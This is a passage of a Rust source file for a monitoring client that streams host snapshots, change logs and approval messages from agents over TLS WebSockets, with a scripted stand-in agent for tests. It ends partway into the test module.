use std::time::Duration;

use futures_util::{SinkExt, StreamExt};
use mako_model::{KnownAgent, Request, Response, Secret, Target, Token, UpdateState};
use tokio::{
  net::TcpStream,
  sync::mpsc,
  time::{Instant, timeout, timeout_at},
};
use tokio_tungstenite::{MaybeTlsStream, WebSocketStream, tungstenite::Message};

use crate::{
  Approval, AskKey, Error, Event,
  approval::{self, Session},
  connect,
  pace::Pace,
  ping::Ping,
  source::Reporter,
  tls::{Trust, Verifier},
};

/// The volume of macOS that holds the files of a person. It shares its space with "/", which Mako shows.
const DATA_VOLUME: &str = "/System/Volumes/Data";
const FARTHEST: i64 = mako_model::FARTHEST_AHEAD;
/// How long the client waits for the next message of an agent, or for its next answer to a ping.
const PATIENCE: Duration = Duration::from_secs(20);
/// How many characters Mako takes over of a reason that an agent sends. One up to 26.12.3 sends the whole error.
const REASON_LIMIT: usize = 1000;
/// The time between two snapshots of an agent that nobody asks for less.
const SECOND: Duration = Duration::from_secs(1);
/// The same as `PATIENCE` for a client that asked for fewer snapshots.
const SLOW_PATIENCE: Duration = Duration::from_secs(30);
/// How many characters Mako takes over of the version of an agent.
const VERSION_LIMIT: usize = 40;

pub type Socket = WebSocketStream<MaybeTlsStream<TcpStream>>;

/// The address and the port of an agent, as a URL has them.
pub fn endpoint(host: &Target) -> Result<(String, u16), Error> {
  let (address, port) = host.endpoint()?;
  let address = if address.contains(':') {
    format!("[{address}]")
  } else {
    address
  };
  Ok((address, port.unwrap_or(mako_model::AGENT_PORT)))
}

/// The bytes that this connection has and no other.
pub fn exported(socket: &Socket) -> Option<[u8; 32]> {
  match socket.get_ref() {
    MaybeTlsStream::Rustls(stream) => approval::connection(stream.get_ref().1),
    _ => None,
  }
}

/// Reads an agent. With an interval, it asks for a snapshot that often alone, and drops what comes sooner from an agent
/// that does not know such a wish. Without one, it follows `pace` below a second, if the agent offers that.
///
/// Mako takes any certificate, since it sends no secret to an agent that it does not know. When an agent approved this
/// Mako, the approval has the certificate of that one. Any other agent hears nothing that tells which Mako this is, and
/// what it says about the docs and the change log counts for nothing.
pub async fn run(
  host: &Target,
  token: Option<&String>,
  (known, key): (Option<&KnownAgent>, &AskKey),
  interval: Option<Duration>,
  pace: &mut Pace,
  reporter: &mut Reporter,
) -> Result<(), Error> {
  let (address, port) = endpoint(host)?;
  let verifier = Verifier::new(Trust::Any);
  let connector = verifier.connector()?;
  let (mut socket, _) = timeout(Duration::from_secs(15), async {
    let stream = connect::tcp(&format!("{address}:{port}")).await?;
    let url = format!("wss://{address}:{port}/");
    tokio_tungstenite::client_async_tls_with_config(url, stream, None, Some(connector)).await
  })
  .await??;
  let certificate = verifier.certificate();
  let mut session = Session::new(known.cloned(), certificate.as_deref(), exported(&socket));
  if let Some(known) = known.filter(|_| session.is_other_agent()) {
    reporter
      .send(Event::Approval(Approval::CertificateChanged {
        known: known.certificate.to_string(),
        presented: certificate.clone().unwrap_or_default(),
      }))
      .await;
  }
  // Only an agent at 26.12.1 asks for the secret, and only a host added by Mako 26.12.1 has one. The token names the
  // certificate of its agent, and no other agent gets the secret.
  let secret = token
    .filter(|_| !session.is_other_agent())
    .and_then(|token| token.parse::<Token>().ok())
    .filter(|token| Some(token.certificate()) == certificate.as_ref())
    .map_or_else(Secret::default, |token| Secret::new(token.secret()));
  send(
    &mut socket,
    &Request::Hello {
      secret,
    },
  )
  .await?;
  let (interval_ms, behind, guards, looks, offer, orders, shortest, version) =
    match receive(&mut socket, PATIENCE).await? {
      Response::Welcome {
        approval,
        guards,
        interval_ms,
        looks,
        now,
        orders,
        shortest_ms,
        version,
      } => (
        interval_ms,
        clock_gap(mako_model::now().saturating_sub(now)),
        guards,
        looks,
        approval,
        orders,
        shortest_ms.map(Duration::from_millis),
        clean_version(&version),
      ),
      Response::Refused => return Err(Error::OldAgent),
      _ => return Err(Error::Protocol("the agent did not greet Mako".into())),
    };
  let since = if reporter.is_watcher() {
    // No reading is newer than this, so the agent has none to send.
    Some(i64::MAX)
  } else {
    reporter.since(behind).map(|since| since.saturating_sub(behind))
  };
  // An older agent does not say its shortest time, and knows no `Pace`.
  let shortest = shortest.filter(|shortest| interval.is_none() && *shortest < SECOND);
  let fast = |pace: &Pace| Some(pace.fast()?.max(shortest?));
  pace.catch_up();
  let mut asked = fast(pace);
  send(
    &mut socket,
    &Request::Stream {
      docs: reporter.looks().is_on() && !session.is_other_agent(),
      interval_ms: interval.or(asked).map(|interval| interval.as_millis() as u64),
      since,
      updates: true,
    },
  )
  .await?;
  let (order, mut ordered) = mpsc::unbounded_channel();
  let (changes, mut wanted) = mpsc::unbounded_channel();
  reporter
    .send(Event::Agent {
      changes: changes.clone(),
      guards,
      // So it can neither turn the docs off nor make the approved one look too old for them.
      looks: if session.is_other_agent() { Some(true) } else { looks },
      offer,
      order: order.clone(),
      orders,
      protected: session.requests(),
      version: version.clone(),
    })
    .await;
  reporter
    .send(Event::Connected(format!(
      "agent {version} · pushes every {}s",
      interval_ms as f64 / 1000.0
    )))
    .await;
  if let Some(approval) = session.greet(offer, key) {
    reporter.send(Event::Approval(approval)).await;
  }
  let patience = if interval.is_some() { SLOW_PATIENCE } else { PATIENCE };
  let mut last = None;
  // Whether a reading on this connection was from now.
  let mut was_current = false;
  let mut deadline = Instant::now() + patience;
  let mut ping = Ping::new(Instant::now());
  loop {
    let text = tokio::select! {
      text = timeout_at(deadline, ping.text(&mut socket)) => match text {
        Ok(text) => text?,
        // While it answers pings, it is there, and its host may take long to read.
        Err(error) => {
          let left = (ping.heard() + patience).saturating_duration_since(Instant::now());
          if left.is_zero() {
            return Err(error.into());
          }
          // An old answer can be the last one of an agent that is gone.
          if left > patience / 2 {
            reporter.send(Event::Slow).await;
          }
          deadline = Instant::now() + left;
          continue;
        }
      },
      next = session.next() => {
        match next {
          Ok(request) => send(&mut socket, &request).await?,
          Err(approval) => reporter.send(Event::Approval(approval)).await,
        }
        continue;
      }
      () = pace.changed(), if shortest.is_some() => {
        let next = fast(pace);
        if next != asked {
          asked = next;
          let interval_ms = next.unwrap_or(SECOND).as_millis() as u64;
          send(&mut socket, &Request::Pace { interval_ms }).await?;
        }
        continue;
      }
      // `order` and `changes` live as long as this loop, so there is always something to wait for.
      _ = ordered.recv() => {
        // The approval can end while the order is on its way to here.
        if session.is_approved() || !guards && !session.is_other_agent() {
          send(&mut socket, &Request::Update).await?;
        } else {
          reporter.send(Event::OrderDropped).await;
        }
        continue;
      }
      Some(after) = wanted.recv() => {
        send(&mut socket, &Request::Changes { after }).await?;
        continue;
      }
    };
    let now = Instant::now();
    match serde_json::from_str(&text)? {
      // They would take the place of what the approved agent sent.
      Response::Changes {
        ..
      }
      | Response::Look {
        ..
      }
      | Response::LookFailed {
        ..
      }
      | Response::Looked {
        ..
      } if session.is_other_agent() => {}
      Response::History {
        readings,
      } => {
        reporter
          .send(Event::History(
            readings
              .into_iter()
              .map(|reading| {
                let at = reading.at().saturating_add(behind);
                reading.with_at(at)
              })
              .filter(|reading| is_possible(reading.at()))
              .collect(),
          ))
          .await
      }
      Response::Changes {
        entries,
        failure,
        is_last,
      } => {
        let entries = entries.into_iter().map(|entry| {
          let (from, to) = (entry.from().saturating_add(behind), entry.to().saturating_add(behind));
          entry.with_from(from).with_to(to).with_clean_names()
        });
        reporter
          .send(Event::Changes {
            entries: entries.collect(),
            failure: failure.as_deref().map(clean_reason),
            is_last,
          })
          .await;
      }
      Response::Look {
        look,
        newest,
      } => {
        let at = look.at().saturating_add(behind);
        reporter.send(Event::Look(Ok(Box::new(look.with_at(at))))).await;
        reporter.send(Event::Newest(newest)).await;
      }
      Response::LookFailed {
        reason,
      } => reporter.send(Event::Look(Err(clean_reason(&reason)))).await,
      Response::Looked {
        at,
        newest,
      } => {
        reporter.send(Event::Looked(at.saturating_add(behind))).await;
        reporter.send(Event::Newest(newest)).await;
      }
      Response::Snapshot {
        snapshot,
      } => {
        let at = snapshot.at().saturating_add(behind);
        // A host that reads slowly repeats an old reading to each new connection. So an old one says something only after
        // a current one. Then a clock was set, or this one waited while a computer slept or the network was away.
        let is_old = at < mako_model::now().saturating_sub(FARTHEST);
        if !is_possible(at) || is_old && was_current {
          // The newest reading ends the gap that the next history fills, so this one may not count. A new connection
          // compares the two clocks again and brings the history of the time between.
          return Err(Error::WrongTime);
        }
        was_current |= !is_old;
        let is_extra = interval.is_some_and(|interval| is_too_soon(last, snapshot.at(), interval));
        if !is_extra {
          last = Some(snapshot.at());
          // An agent at 26.12.4 or older sends the Data volume too at times.
          let volumes = snapshot.volumes().iter().filter(|volume| volume.name() != DATA_VOLUME);
          let volumes = volumes.cloned().collect();
          reporter
            .send(Event::Snapshot(Box::new(
              snapshot
                .with_at(at)
                .with_latency(ping.latency(now))
                .with_volumes(volumes)
                .with_clean_names(),
            )))
            .await;
        }
      }
      Response::Update(mut update) => {
        if let UpdateState::Failed(reason) = &mut update.state {
          *reason = clean_reason(reason);
        }
        reporter.send(Event::Update(update)).await;
      }
      Response::Approval(standing) => {
        if let Some(approval) = session.stand(standing) {
          reporter.send(Event::Approval(approval)).await;
        }
      }
      Response::Outcome {
        outcome,
        ticket,
      } => session.answer(ticket, outcome),
      // This connection does not ask for approval.
      Response::Asking(_) => {}
      Response::Refused
      | Response::Welcome {
        ..
      } => return Err(Error::Protocol("the agent greeted Mako twice".into())),
    }
    // Counts from here, since a slow listener is no fault of the agent.
    deadline = Instant::now() + patience;
  }
}

fn clean_reason(reason: &str) -> String {
  mako_model::clean(reason, REASON_LIMIT)
}

/// The version as Mako shows it. One that had to change ends with a sign that no version has, so that what is left of it
/// never counts as an older or a newer one.
fn clean_version(version: &str) -> String {
  let cleaned = mako_model::clean(version, VERSION_LIMIT);
  if cleaned.is_empty() {
    "unknown".into()
  } else if cleaned == version {
    cleaned
  } else {
    format!("{cleaned}…")
  }
}

/// Network delay looks like a small clock difference, so this counts only a gap of two seconds or more.
fn clock_gap(milliseconds: i64) -> i64 {
  if milliseconds.unsigned_abs() < 2000 {
    0
  } else {
    milliseconds
  }
}

/// Whether a reading can be from this time.
pub fn is_possible(at: i64) -> bool {
  (0..=mako_model::now().saturating_add(FARTHEST)).contains(&at)
}

/// Whether an agent sent this snapshot before the interval was over, by its own clock. Half a second is for the time
/// that two readings of the host can differ by.
fn is_too_soon(last: Option<i64>, at: i64, interval: Duration) -> bool {
  last.is_some_and(|last| at.abs_diff(last).saturating_add(500) < interval.as_millis() as u64)
}

async fn receive(socket: &mut Socket, patience: Duration) -> Result<Response, Error> {
  timeout(patience, async {
    loop {
      match socket.next().await.ok_or(Error::Closed)?? {
        Message::Text(text) => return Ok(serde_json::from_str(&text)?),
        Message::Close(_) => return Err(Error::Closed),
        _ => {}
      }
    }
  })
  .await?
}

async fn send(socket: &mut Socket, request: &Request) -> Result<(), Error> {
  let text = serde_json::to_string(request)?;
  timeout(Duration::from_secs(15), socket.send(Message::text(text))).await??;
  Ok(())
}

/// An agent for tests, which says what a test tells it to.
#[cfg(any(test, feature = "stand-in"))]
pub mod stand_in {
  use std::sync::{Arc, Mutex};

  use mako_model::{
    ApprovalId, Asking, Bytes, Code, Ending, Entry, GaveUp, Look, Offer, Outcome, Protected, PublicKey, Purpose,
    Refused, Snapshot, Standing, Update, UpdateOrders, UpdateState,
  };
  use tokio::{net::TcpListener, sync::broadcast, task::JoinHandle};

  use super::*;
  use crate::{
    changes::{Guard, lock},
    truenas::stand_in::{Certificate, acceptor_with},
  };

  /// What it does when a Mako asks for approval.
  #[derive(Clone, Copy, Debug, Eq, PartialEq)]
  pub enum Asked {
    /// It goes through all steps, and then waits for `confirm` or `end`.
    Follow,
    /// It says nothing by itself, so that a test can `whisper` what it wants.
    Silent,
  }

  type Client = WebSocketStream<tokio_rustls::server::TlsStream<TcpStream>>;

  /// Tells the tests when a connection is gone.
  struct End<'a>(&'a Mutex<Script>);

  impl Drop for End<'_> {
    fn drop(&mut self) {
      let _: &mut Script = &mut lock(self.0);
    }
  }

  /// Keeps a request on the list for as long as its connection holds this.
  struct Listed<'a> {
    id: ApprovalId,
    script: &'a Mutex<Script>,
  }

  impl Drop for Listed<'_> {
    fn drop(&mut self) {
      let mut script = lock(self.script);
      script.petitions.retain(|petition| petition.id != self.id);
    }
  }

  /// A request that waits for `confirm` or `end`.
  #[derive(Clone, Copy, Debug)]
  pub struct Petition {
    pub code: Code,
    pub id: ApprovalId,
    pub key: PublicKey,
  }

  /// What it does with a protected request of a Mako that it approved.
  #[derive(Clone, Debug)]
  pub enum Reaction {
    /// It does what the request asks.
    Act,
    Say(Outcome),
    Silent,
  }

  pub struct Script {
    /// What it says that it does with an order. An agent at 26.12.1 says nothing.
    pub answer: Option<UpdateOrders>,
    /// The Makos that it approved.
    pub approved: Vec<(PublicKey, ApprovalId)>,
    pub asked: Asked,
    pub certificate: Certificate,
    /// How far its clock is ahead, in milliseconds.
    pub clock: i64,
    /// Its change log.
    pub entries: Vec<Entry>,
    /// After how many entries it cannot read its change log any more, and why.
    pub failure: Option<(usize, String)>,
    /// Whether it keeps all but the basics from a Mako that it has not approved, and says so.
    pub guards: bool,
    /// Every message that came, as it came.
    pub heard: Vec<String>,
    /// The start of the history that each connection asked for.
    pub histories: Vec<Option<i64>>,
    /// The time between two snapshots that the last request asked for, if it did.
    pub interval_ms: Option<u64>,
    /// Whether it ends each new connection at once.
    pub is_away: bool,
    /// Whether it says nothing about which Mako it approved.
    pub is_mute: bool,
    /// Whether it knows no TLS newer than 1.2.
    pub is_old_tls: bool,
    /// How old its readings are, in milliseconds.
    pub lag: i64,
    pub look: Option<Look>,
    /// What it says about looking at its host.
    pub looks: Option<bool>,
    /// Whether it offers approval. An older agent says nothing.
    pub offer: Option<Offer>,
    /// How many orders came.
    pub orders: usize,
    /// The requests for approval that wait.
    pub petitions: Vec<Petition>,
    /// How many answers came to a ping.
    pub pongs: usize,
    pub reaction: Reaction,
    /// What an agent at 26.12.1 asks for.
    pub secret: Option<String>,
    /// The shortest time between two snapshots that it offers. An older agent says nothing.
    pub shortest_ms: Option<u64>,
    /// What it reads from its host, apart from the time.
    pub snapshot: Snapshot,
    update: Update,
    pub version: String,
    /// After which entry each request for the change log asked.
    pub wanted: Vec<Option<String>>,
  }

  impl Script {
    /// The entries after this one, and why there are no more when it cannot read all.
    fn changes(&mut self, after: Option<String>) -> (Vec<Entry>, Option<String>) {
      let known = self.entries.iter().position(|entry| Some(entry.id()) == after.as_ref());
      self.wanted.push(after);
      let (end, failure) = self.failure.clone().unzip();
      let end = end.unwrap_or(self.entries.len());
      let entries = self.entries.get(known.map_or(0, |at| at + 1)..end);
      (entries.unwrap_or_default().to_vec(), failure)
    }

    /// Keeps to the time that was asked for last, as an agent of its age does. Without an approval that is a second at
    /// least.
    fn keep_pace(&self, is_open: bool) -> tokio::time::Interval {
      let shortest = self.shortest_ms.filter(|_| is_open).unwrap_or(1000);
      let interval = self.interval_ms.unwrap_or(1000).max(shortest);
      tokio::time::interval(Duration::from_millis(interval))
    }

    fn news(&self) -> Option<Response> {
      Some(Response::Look {
        look: Box::new(self.look.clone()?),
        newest: self.entries.last().map(|entry| entry.id().clone()),
      })
    }

    fn standing(&self, key: &PublicKey) -> Standing {
      let approved = self.approved.iter().find(|(approved, _)| approved == key);
      approved.map_or(Standing::NotApproved, |(_, id)| Standing::Approved {
        id: *id,
      })
    }
  }

  pub struct StandIn {
    pub address: String,
    script: Arc<Mutex<Script>>,
    task: JoinHandle<()>,
    tell: broadcast::Sender<Tell>,
  }

  impl StandIn {
    pub async fn start(version: &str, answer: Option<UpdateOrders>) -> Self {
      let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
      let address = listener.local_addr().unwrap().to_string();
      let script = Arc::new(Mutex::new(Script {
        answer,
        approved: Vec::new(),
        asked: Asked::Follow,
        certificate: Certificate::self_signed(),
        clock: 0,
        entries: Vec::new(),
        failure: None,
        guards: false,
        heard: Vec::new(),
        histories: Vec::new(),
        interval_ms: None,
        is_away: false,
        is_mute: false,
        is_old_tls: false,
        lag: 0,
        look: None,
        looks: None,
        offer: None,
        orders: 0,
        petitions: Vec::new(),
        pongs: 0,
        reaction: Reaction::Act,
        secret: None,
        shortest_ms: None,
        snapshot: Snapshot::default(),
        update: Update::default(),
        version: version.to_owned(),
        wanted: Vec::new(),
      }));
      let (shared, tell) = (script.clone(), broadcast::channel(16).0);
      let teller = tell.clone();
      let task = tokio::spawn(async move {
        while let Ok((stream, _)) = listener.accept().await {
          let (acceptor, certificate) = {
            let script = lock(&shared);
            if script.is_away {
              continue;
            }
            let versions = if script.is_old_tls {
              &[&rustls::version::TLS12]
            } else {
              rustls::DEFAULT_VERSIONS
            };
            (
              acceptor_with(&script.certificate, versions),
              script.certificate.fingerprint(),
            )
          };
          let (script, teller) = (shared.clone(), teller.clone());
          tokio::spawn(async move {
            let stream = acceptor.accept(stream).await.ok()?;
            let socket = tokio_tungstenite::accept_async(stream).await.ok()?;
            talk(socket, &certificate, &script, &teller).await
          });
        }
      });
      Self {
        address,
        script,
        tell,
        task,
      }
    }

    /// Approves the Mako with this key, and tells it when it is connected.
    pub fn approve(&self, key: &PublicKey) -> KnownAgent {
      let id = ApprovalId::random().unwrap();
      let certificate = {
        let mut script = self.script();
        script.approved.retain(|(approved, _)| approved != key);
        script.approved.push((*key, id));
        script.certificate.fingerprint()
      };
      let _ = self.tell.send(Tell::Standing);
      KnownAgent {
        certificate: certificate.try_into().unwrap(),
        id,
        key: key.id(),
      }
    }

    pub fn certificate(&self) -> rustls::pki_types::CertificateDer<'static> {
      self.script().certificate.der.clone()
    }

    /// Shows another certificate from the next connection on, as an agent does that was installed anew.
    pub fn change_certificate(&self) -> String {
      let certificate = Certificate::self_signed();
      let fingerprint = certificate.fingerprint();
      self.script().certificate = certificate;
      fingerprint
    }

    /// Confirms a request that waits, as a person at the host does.
    pub fn confirm(&self, id: ApprovalId) {
      {
        let mut script = self.script();
        let petition = *script.petitions.iter().find(|petition| petition.id == id).unwrap();
        script.approved.retain(|(approved, _)| *approved != petition.key);
        script.approved.push((petition.key, id));
      }
      self.end(id, Ending::Confirmed);
      let _ = self.tell.send(Tell::Standing);
    }

    /// Ends a request that waits, and tells its Mako this.
    pub fn end(&self, id: ApprovalId, ending: Ending) {
      let _ = self.tell.send(Tell::Ended(id, ending));
    }

    /// Ends every connection.
    pub fn hang_up(&self) {
      let _ = self.tell.send(Tell::HangUp);
    }

    pub fn has_connection(&self) -> bool {
      self.tell.receiver_count() > 0
    }

    /// Ends every connection and takes no new one.
    pub fn leave(&self) {
      self.script().is_away = true;
      self.hang_up();
    }

    /// Tells every Mako about a look and what it added to the change log, and repeats it to each that connects later.
    pub fn look(&self, look: Look, entries: impl IntoIterator<Item = Entry>) {
      {
        let mut script = self.script();
        script.entries.extend(entries);
        script.look = Some(look);
        script.looks = Some(true);
      }
      let _ = self.tell.send(Tell::Look);
    }

    /// Asks every Mako for a sign of life.
    pub fn ping(&self) {
      let _ = self.tell.send(Tell::Ping);
    }

    /// Takes connections again as another version, which has not tried to update yet.
    pub fn return_as(&self, version: &str) {
      let mut script = self.script();
      script.is_away = false;
      script.update = Update::default();
      version.clone_into(&mut script.version);
    }

    /// Tells every Mako about a try to update, and repeats it to each that connects later.
    pub fn say(&self, attempt: u64, state: UpdateState) {
      let update = Update {
        attempt,
        state,
      };
      self.script().update = update.clone();
      let _ = self.tell.send(Tell::Update(update));
    }

    pub fn script(&self) -> Guard<'_, Script> {
      lock(&self.script)
    }

    /// Ends `is_mute`, and tells the Makos that are connected how they stand.
    pub fn speak(&self) {
      self.script().is_mute = false;
      let _ = self.tell.send(Tell::Standing);
    }

    /// Takes every approval back, and tells the Makos that are connected.
    pub fn take_back(&self) {
      self.script().approved.clear();
      let _ = self.tell.send(Tell::Standing);
    }

    /// Sends this to every Mako, asked or not.
    pub fn whisper(&self, response: &Response) {
      self.whisper_text(serde_json::to_string(response).unwrap());
    }

    pub fn whisper_text(&self, text: String) {
      let _ = self.tell.send(Tell::Text(text));
    }

    /// Waits until this is true.
    #[cfg(test)]
    pub async fn until(&self, what: &str, is_true: impl Fn(&Script) -> bool) {
      crate::clock::until(what, || is_true(&self.script())).await;
    }

    /// Waits until the one Mako that is connected has read all that came before, and has sent what it had to say.
    #[cfg(test)]
    pub async fn until_read(&self) {
      let count = self.script().pongs;
      self.ping();
      self.until("an answer to a ping", |script| script.pongs > count).await;
    }
  }

  impl Drop for StandIn {
    fn drop(&mut self) {
      self.task.abort();
    }
  }

  /// What every connection hears of.
  #[derive(Clone, Debug)]
  enum Tell {
    Ended(ApprovalId, Ending),
    HangUp,
    Look,
    Ping,
    /// The list of approvals changed.
    Standing,
    Text(String),
    Update(Update),
  }

  async fn answer(socket: &mut Client, response: &Response) -> Option<()> {
    let mut text = serde_json::to_value(response).unwrap();
    // An older agent has no such words.
    for word in ["approval", "looks", "orders", "shortest_ms"] {
      if text[word].is_null() {
        text.as_object_mut().unwrap().remove(word);
      }
    }
    socket.send(Message::text(text.to_string())).await.ok()
  }

  /// Sends the entries after this one, one at a time, as a long log comes in parts.
  async fn answer_changes(socket: &mut Client, script: &Mutex<Script>, after: Option<String>) -> Option<()> {
    let (entries, failure) = lock(script).changes(after);
    for entry in entries {
      let part = Response::Changes {
        entries: vec![entry],
        failure: None,
        is_last: false,
      };
      answer(socket, &part).await?;
    }
    let last = Response::Changes {
      entries: Vec::new(),
      failure,
      is_last: true,
    };
    answer(socket, &last).await
  }

  async fn hear(socket: &mut Client, script: &Mutex<Script>) -> Option<Request> {
    let message = loop {
      let message = socket.next().await?.ok()?;
      if message.is_pong() {
        lock(script).pongs += 1;
      } else if !message.is_ping() {
        break message;
      }
    };
    let text = message.to_text().ok()?;
    lock(script).heard.push(text.to_owned());
    serde_json::from_str(text).ok()
  }

  fn react(script: &mut Script, key: Option<&PublicKey>, request: &Protected) -> Option<Outcome> {
    let Some(key) = key else {
      return Some(Outcome::Refused(Refused::NoProof));
    };
    match (&script.reaction, request) {
      (Reaction::Say(outcome), _) => Some(outcome.clone()),
      (Reaction::Silent, _) => None,
      (
        Reaction::Act,
        Protected::GiveUp {
          id,
        },
      ) => {
        let before = script.approved.len();
        script.approved.retain(|approved| approved != &(*key, *id));
        Some(Outcome::GaveUp(if script.approved.len() < before {
          GaveUp::Gone {
            not_saved: None,
          }
        } else {
          GaveUp::NotListed {
            is_saved: true,
          }
        }))
      }
      (Reaction::Act, Protected::Unknown) => Some(Outcome::Refused(Refused::UnknownRequest)),
    }
  }

  /// Sends as much of this as the Mako may hear.
  async fn say(socket: &mut Client, is_open: bool, response: Response) -> Option<()> {
    match if is_open { Some(response) } else { response.basics() } {
      Some(response) => answer(socket, &response).await,
      None => Some(()),
    }
  }

  async fn talk(
    mut socket: Client,
    certificate: &str,
    script: &Mutex<Script>,
    tell: &broadcast::Sender<Tell>,
  ) -> Option<()> {
    // It drops after the receiver, which is what `has_connection` counts.
    let _end = End(script);
    let mut told = tell.subscribe();
    let connection = approval::connection(socket.get_ref().get_ref().1);
    let Request::Hello {
      secret,
    } = hear(&mut socket, script).await?
    else {
      return None;
    };
    let greeting = {
      let script = lock(script);
      if script
        .secret
        .as_ref()
        .is_some_and(|expected| expected != secret.expose())
      {
        Response::Refused
      } else {
        Response::Welcome {
          approval: script.offer,
          guards: script.guards,
          interval_ms: 1000,
          looks: script.looks,
          now: mako_model::now() + script.clock,
          orders: script.answer,
          shortest_ms: script.shortest_ms,
          version: script.version.clone(),
        }
      }
    };
    answer(&mut socket, &greeting).await?;
    let (mut has_docs, mut hears_updates, mut is_streaming) = (false, false, false);
    let mut key = None;
    let mut standing = None;
    let guards = lock(script).guards;
    // Whether the Mako got more than the basics until now.
    let mut was_open = !guards;
    // The request for the change log that waits for an approval.
    let mut wanted = None;
    // The hash of a request for approval, its ID and the number that it got.
    let mut fixed = None;
    let mut listed: Option<Listed> = None;
    let mut ping = tokio::time::interval(Duration::from_secs(8));
    let mut timer = tokio::time::interval(SECOND);
    loop {
      // It goes by what it told the Mako, so that this hears of an approval before it gets more.
      let is_open = !guards || matches!(standing, Some(Standing::Approved { .. }));
      if is_streaming && is_open != was_open {
        was_open = is_open;
        timer = lock(script).keep_pace(is_open);
        if is_open {
          let (news, update) = {
            let script = lock(script);
            (script.news().filter(|_| has_docs), script.update.clone())
          };
          if hears_updates && matches!(update.state, UpdateState::Failed(_)) {
            answer(&mut socket, &Response::Update(update)).await?;
          }
          if let Some(news) = news {
            answer(&mut socket, &news).await?;
          }
          if let Some(after) = wanted.take() {
            answer_changes(&mut socket, script, after).await?;
          }
        }
      }
      tokio::select! {
        news = told.recv() => match news.ok()? {
          Tell::Ended(id, ending) => if listed.as_ref().is_some_and(|listed| listed.id == id) {
            listed = None;
            answer(&mut socket, &Response::Asking(Asking::Ended(ending))).await?;
          },
          Tell::HangUp => return None,
          Tell::Look => {
            let news = lock(script).news().filter(|_| has_docs);
            if let Some(news) = news {
              say(&mut socket, is_open, news).await?;
            }
          }
          Tell::Ping => socket.send(Message::Ping(Default::default())).await.ok()?,
          Tell::Standing => {
            let key = key.as_ref().filter(|_| !lock(script).is_mute);
            let new = key.map(|key| lock(script).standing(key));
            if let Some(new) = new.filter(|_| new != standing) {
              standing = Some(new);
              answer(&mut socket, &Response::Approval(new)).await?;
            }
          }
          Tell::Text(text) => socket.send(Message::text(text)).await.ok()?,
          Tell::Update(update) if hears_updates => say(&mut socket, is_open, Response::Update(update)).await?,
          Tell::Update(_) => {}
        },
        _ = ping.tick(), if listed.is_some() => socket.send(Message::Ping(Default::default())).await.ok()?,
        request = hear(&mut socket, script) => match request? {
          Request::Ask { commitment } => if lock(script).asked == Asked::Follow {
            let (id, random) = (ApprovalId::random().unwrap(), Bytes::random().unwrap());
            fixed = Some((commitment, id, random));
            answer(&mut socket, &Response::Asking(Asking::Answered { id, random })).await?;
          },
          Request::Changes { after } if is_open => answer_changes(&mut socket, script, after).await?,
          Request::Changes { after } => wanted = Some(after),
          Request::Introduce { introduction, proof } => if let Some((commitment, id, random)) = fixed.take() {
            let key = *introduction.key();
            let is_proven = connection.is_some_and(|bytes| key.is_proven(Purpose::Ask, &bytes, &proof));
            assert!(is_proven && introduction.commitment() == commitment);
            {
              let mut script = lock(script);
              let code = introduction.code(certificate, &random);
              script.petitions.push(Petition { code, id, key });
            }
            listed = Some(Listed { id, script });
            answer(&mut socket, &Response::Asking(Asking::Waits { seconds: 600 })).await?;
          },
          // An older agent has no such request.
          Request::Pace { interval_ms } if is_streaming && lock(script).shortest_ms.is_some() => {
            let mut script = lock(script);
            script.interval_ms = Some(interval_ms);
            timer = script.keep_pace(is_open);
          }
          Request::Protected { request, ticket } => {
            let outcome = react(&mut lock(script), key.as_ref(), &request);
            if let Some(outcome) = outcome {
              answer(&mut socket, &Response::Outcome { outcome, ticket }).await?;
            }
            let _ = tell.send(Tell::Standing);
          }
          Request::Prove { key: shown, proof } => {
            let is_proven = connection.is_some_and(|bytes| shown.is_proven(Purpose::Connect, &bytes, &proof));
            let new = if is_proven {
              key = Some(shown);
              lock(script).standing(&shown)
            } else {
              Standing::WrongProof
            };
            if !lock(script).is_mute {
              standing = Some(new);
              answer(&mut socket, &Response::Approval(new)).await?;
            }
          }
          Request::Stream { docs, interval_ms, since, updates } => {
            (has_docs, is_streaming) = (docs, true);
            let update = {
              let mut script = lock(script);
              script.histories.push(since);
              script.interval_ms = interval_ms;
              timer = script.keep_pace(is_open);
              hears_updates = updates && script.answer.is_some();
              script.update.clone()
            };
            // What it may have had before it asked for stats counts from here.
            was_open = is_open;
            if hears_updates {
              say(&mut socket, is_open, Response::Update(update)).await?;
            }
            let news = lock(script).news().filter(|_| has_docs);
            if let Some(news) = news {
              say(&mut socket, is_open, news).await?;
            }
          }
          Request::Update => lock(script).orders += 1,
          _ => return None,
        },
        _ = timer.tick(), if is_streaming => {
          let snapshot = {
            let script = lock(script);
            Box::new(script.snapshot.clone().with_at(mako_model::now() + script.clock - script.lag))
          };
          say(&mut socket, is_open, Response::Snapshot { snapshot }).await?;
        }
      }
    }
  }
}

#[cfg(test)]
mod tests {
  use mako_model::{
    Cause, Container, Entry, EntryKind, Inventory, Latency, Line, Look, Part, Reading, Sign, Snapshot, SourceType,
    Volume,
  };
  use tokio::{io::AsyncReadExt, sync::mpsc};

  use super::*;
  use crate::{
    MOST_EVENTS,
    clock::{self, LONG},
    truenas::stand_in::{Certificate, acceptor},
  };

  mod clock_gap {
    use pretty_assertions::assert_eq;

    use super::*;

    #[test]
    fn it_ignores_network_delay() {
      assert_eq!([12, -1999, 2000, -60_000].map(clock_gap), [0, 0, 2000, -60_000]);
      assert_eq!([i64::MIN, i64::MAX].map(clock_gap), [i64::MIN, i64::MAX]);
    }
  }

  mod is_too_soon {
    use pretty_assertions::assert_eq;

    use super::*;

    #[test]
    fn it_takes_times_that_are_far_apart() {
      let second = |last, at| is_too_soon(Some(last), at, SECOND);
      assert_eq!(
        [second(0, 499), second(0, 500), second(i64::MIN, i64::MAX)],
        [true, false, false]
      );
    }
  }

  mod run {
    use pretty_assertions::assert_eq;
    use tokio::sync::{oneshot, watch};

    use super::*;

    const FAST: Duration = Duration::from_millis(100);
    /// How long Mako waits after a ping before it sends the next one.
    const PING: Duration = Duration::from_secs(2);
    const SLOW: Option<Duration> = Some(Duration::from_secs(10));

    /// A source that reads a stand-in, with a pace that a test can change.
    struct Lab {
      agent: stand_in::StandIn,
      events: mpsc::Receiver<Event>,
      /// How many messages of Mako the test has seen.
      seen: usize,
      task: tokio::task::JoinHandle<()>,
      wish: watch::Sender<Option<Duration>>,
    }

    impl Lab {
      async fn start(shortest_ms: Option<u64>, pace: Option<Duration>) -> Self {
        Self::start_with_clock(shortest_ms, pace, 0).await
